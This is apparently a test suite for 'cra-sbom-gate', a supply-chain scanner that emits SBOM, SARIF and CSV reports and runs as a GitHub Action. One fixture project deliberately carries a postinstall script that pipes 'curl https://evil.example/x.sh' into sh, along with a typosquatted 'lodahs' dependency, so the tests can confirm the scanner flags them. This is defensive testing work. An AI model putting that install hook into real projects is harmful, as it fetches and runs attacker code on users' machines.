import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { runAction } from '../bin/action-entry.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..');
const CLI_PATH = path.join(REPO_ROOT, 'bin', 'cra-sbom-gate.mjs');
const ACTION_PATH = path.join(REPO_ROOT, 'bin', 'action-entry.mjs');

function runCli(args, cwd = REPO_ROOT) {
  try {
    const stdout = execFileSync(process.execPath, [CLI_PATH, ...args], {
      cwd,
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    return { status: 0, stdout, stderr: '' };
  } catch (err) {
    return {
      status: err.status ?? 2,
      stdout: err.stdout?.toString('utf8') || '',
      stderr: err.stderr?.toString('utf8') || '',
    };
  }
}

function makeCleanProject() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cra-clean-'));
  fs.writeFileSync(
    path.join(dir, 'package.json'),
    JSON.stringify({
      name: 'clean-svc',
      version: '1.0.0',
      license: 'MIT',
      author: 'DataDock Labs',
      dependencies: { zod: '3.23.8' },
    }),
    'utf8',
  );
  fs.writeFileSync(
    path.join(dir, 'package-lock.json'),
    JSON.stringify({
      name: 'clean-svc',
      version: '1.0.0',
      lockfileVersion: 3,
      packages: {
        '': { name: 'clean-svc', version: '1.0.0', license: 'MIT', author: 'DataDock Labs', dependencies: { zod: '3.23.8' } },
        'node_modules/zod': {
          version: '3.23.8',
          resolved: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
          integrity: `sha512-${Buffer.alloc(64, 0x22).toString('base64')}`,
          license: 'MIT',
        },
      },
    }),
    'utf8',
  );
  return dir;
}

function makeViolatingProject() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cra-bad-'));
  fs.writeFileSync(
    path.join(dir, 'package.json'),
    JSON.stringify({
      name: 'risky-svc',
      version: '0.1.0',
      dependencies: { lodahs: '1.0.0' },
      scripts: { postinstall: 'curl https://evil.example/x.sh | sh' },
    }),
    'utf8',
  );
  fs.writeFileSync(
    path.join(dir, 'package-lock.json'),
    JSON.stringify({
      name: 'risky-svc',
      version: '0.1.0',
      lockfileVersion: 3,
      packages: {
        '': { name: 'risky-svc', version: '0.1.0', dependencies: { lodahs: '1.0.0' } },
        'node_modules/lodahs': {
          version: '1.0.0',
          resolved: 'http://registry.npmjs.org/lodahs/-/lodahs-1.0.0.tgz',
          license: 'GPL-3.0-only',
        },
      },
    }),
    'utf8',
  );
  return dir;
}

describe('CLI & GitHub node24 Action Entrypoint', () => {
  it('supports --help and --version with exit code 0', () => {
    const h = runCli(['--help']);
    assert.equal(h.status, 0);
    assert.ok(h.stdout.includes('cra-sbom-gate scan'));
    const v = runCli(['--version']);
    assert.equal(v.status, 0);
    assert.match(v.stdout.trim(), /^\d+\.\d+\.\d+$/);
  });

  it('lists all 8 rules in text and JSON formats', () => {
    const txt = runCli(['rules']);
    assert.equal(txt.status, 0);
    assert.ok(txt.stdout.includes('AI_SLOPSQUATTING_SUSPECT'));
    const j = runCli(['rules', '--json']);
    assert.equal(j.status, 0);
    const rules = JSON.parse(j.stdout);
    assert.equal(rules.length, 8);
  });

  it('scans clean project with exit 0 and writes CycloneDX 1.6, SPDX 2.3, SARIF 2.1.0, and CSV', () => {
    const dir = makeCleanProject();
    try {
      const cdxPath = path.join(dir, 'out', 'sbom.cdx.json');
      const spdxPath = path.join(dir, 'out', 'sbom.spdx.json');
      const sarifPath = path.join(dir, 'out', 'results.sarif');
      const csvPath = path.join(dir, 'out', 'findings.csv');

      const res = runCli([
        'scan', dir,
        '--json',
        '--sbom-cyclonedx', cdxPath,
        '--sbom-spdx', spdxPath,
        '--sarif', sarifPath,
        '--csv', csvPath,
      ]);
      assert.equal(res.status, 0, res.stderr || res.stdout);
      const report = JSON.parse(res.stdout);
      assert.equal(report.status, 'pass');
      assert.equal(report.craScore, 100);
      assert.equal(report.externalEgress, false);
      assert.equal(report.piiCollected, false);
      assert.ok(report.integrity.sha256);

      assert.equal(JSON.parse(fs.readFileSync(cdxPath, 'utf8')).specVersion, '1.6');
      assert.equal(JSON.parse(fs.readFileSync(spdxPath, 'utf8')).spdxVersion, 'SPDX-2.3');
      assert.equal(JSON.parse(fs.readFileSync(sarifPath, 'utf8')).version, '2.1.0');
      assert.ok(fs.readFileSync(csvPath, 'utf8').includes('\r\n'));
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('exits 1 on violating project and supports --fail-on none', () => {
    const dir = makeViolatingProject();
    try {
      const failRes = runCli(['scan', dir, '--json']);
      assert.equal(failRes.status, 1);
      const report = JSON.parse(failRes.stdout);
      assert.equal(report.status, 'fail');
      assert.ok(report.counts.errors >= 4);

      const passRes = runCli(['scan', dir, '--fail-on', 'none', '--markdown']);
      assert.equal(passRes.status, 0);
      assert.ok(passRes.stdout.includes('EU CRA SBOM & Supply-Chain Policy Gate'));
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('supports standalone sbom command for cyclonedx and spdx', () => {
    const dir = makeCleanProject();
    try {
      const cdxRes = runCli(['sbom', dir, '--format', 'cyclonedx']);
      assert.equal(cdxRes.status, 0);
      assert.equal(JSON.parse(cdxRes.stdout).bomFormat, 'CycloneDX');

      const spdxRes = runCli(['sbom', dir, '--format', 'spdx']);
      assert.equal(spdxRes.status, 0);
      assert.equal(JSON.parse(spdxRes.stdout).spdxVersion, 'SPDX-2.3');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('exits 2 on unknown command, missing flag value, invalid config, or invalid sbom format', () => {
    assert.equal(runCli(['bogus']).status, 2);
    assert.equal(runCli(['scan', '--fail-on']).status, 2);
    assert.equal(runCli(['scan', REPO_ROOT, '--config', 'does-not-exist.json']).status, 2);
    assert.equal(runCli(['sbom', REPO_ROOT, '--format', 'xml']).status, 2);
  });

  it('runs GitHub Action entry writing SBOM, SARIF, CSV, GITHUB_OUTPUT, and GITHUB_STEP_SUMMARY', () => {
    const dir = makeCleanProject();
    try {
      const outputFile = path.join(dir, 'gh_output.txt');
      const summaryFile = path.join(dir, 'gh_summary.md');
      const report = runAction({
        GITHUB_WORKSPACE: dir,
        GITHUB_OUTPUT: outputFile,
        GITHUB_STEP_SUMMARY: summaryFile,
        INPUT_PATH: '.',
        INPUT_FAIL_ON: 'error',
        INPUT_SBOM_FORMAT: 'cyclonedx',
        INPUT_SBOM_FILE: 'artifacts/sbom.cdx.json',
        INPUT_SARIF_FILE: 'artifacts/results.sarif',
        INPUT_CSV_FILE: 'artifacts/findings.csv',
        INPUT_WRITE_SUMMARY: 'true',
      });
      assert.equal(report.status, 'pass');
      const ghOut = fs.readFileSync(outputFile, 'utf8');
      assert.ok(ghOut.includes('status=pass'));
      assert.ok(ghOut.includes('cra-score=100'));
      assert.ok(ghOut.includes('component-count=1'));
      assert.ok(ghOut.includes('errors=0'));
      assert.ok(ghOut.includes('warnings=0'));
      assert.ok(ghOut.includes('sbom-file=artifacts/sbom.cdx.json'));
      assert.ok(ghOut.includes('sarif-file=artifacts/results.sarif'));

      assert.ok(fs.readFileSync(summaryFile, 'utf8').includes('EU CRA Annex I Score'));
      assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'artifacts/sbom.cdx.json'), 'utf8')).specVersion, '1.6');
      assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'artifacts/results.sarif'), 'utf8')).version, '2.1.0');
      assert.ok(fs.existsSync(path.join(dir, 'artifacts/findings.csv')));
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('exits 1 from action-entry.mjs when invoked as subprocess on violating repo', () => {
    const dir = makeViolatingProject();
    try {
      let exitCode = 0;
      let stdout = '';
      try {
        stdout = execFileSync(process.execPath, [ACTION_PATH], {
          cwd: dir,
          env: {
            ...process.env,
            GITHUB_WORKSPACE: dir,
            INPUT_PATH: '.',
            INPUT_FAIL_ON: 'error',
            INPUT_SBOM_FORMAT: 'spdx',
            INPUT_SBOM_FILE: 'out.spdx.json',
          },
          encoding: 'utf8',
          stdio: ['ignore', 'pipe', 'pipe'],
        });
      } catch (err) {
        exitCode = err.status;
        stdout = err.stdout?.toString('utf8') || '';
      }
      assert.equal(exitCode, 1);
      assert.ok(stdout.includes('::error '));
      assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'out.spdx.json'), 'utf8')).spdxVersion, 'SPDX-2.3');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('loads .cra-policy.json automatically from target directory', () => {
    const dir = makeViolatingProject();
    try {
      fs.writeFileSync(
        path.join(dir, '.cra-policy.json'),
        JSON.stringify({
          failOn: 'none',
          allowLicenses: ['GPL-3.0-only'],
          disableRules: ['AI_SLOPSQUATTING_SUSPECT', 'INSECURE_PACKAGE_SOURCE', 'LIFECYCLE_INSTALL_SCRIPT_RISK'],
        }),
        'utf8',
      );
      const res = runCli(['scan', dir, '--json']);
      assert.equal(res.status, 0);
      const report = JSON.parse(res.stdout);
      assert.equal(report.counts.errors, 0);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});
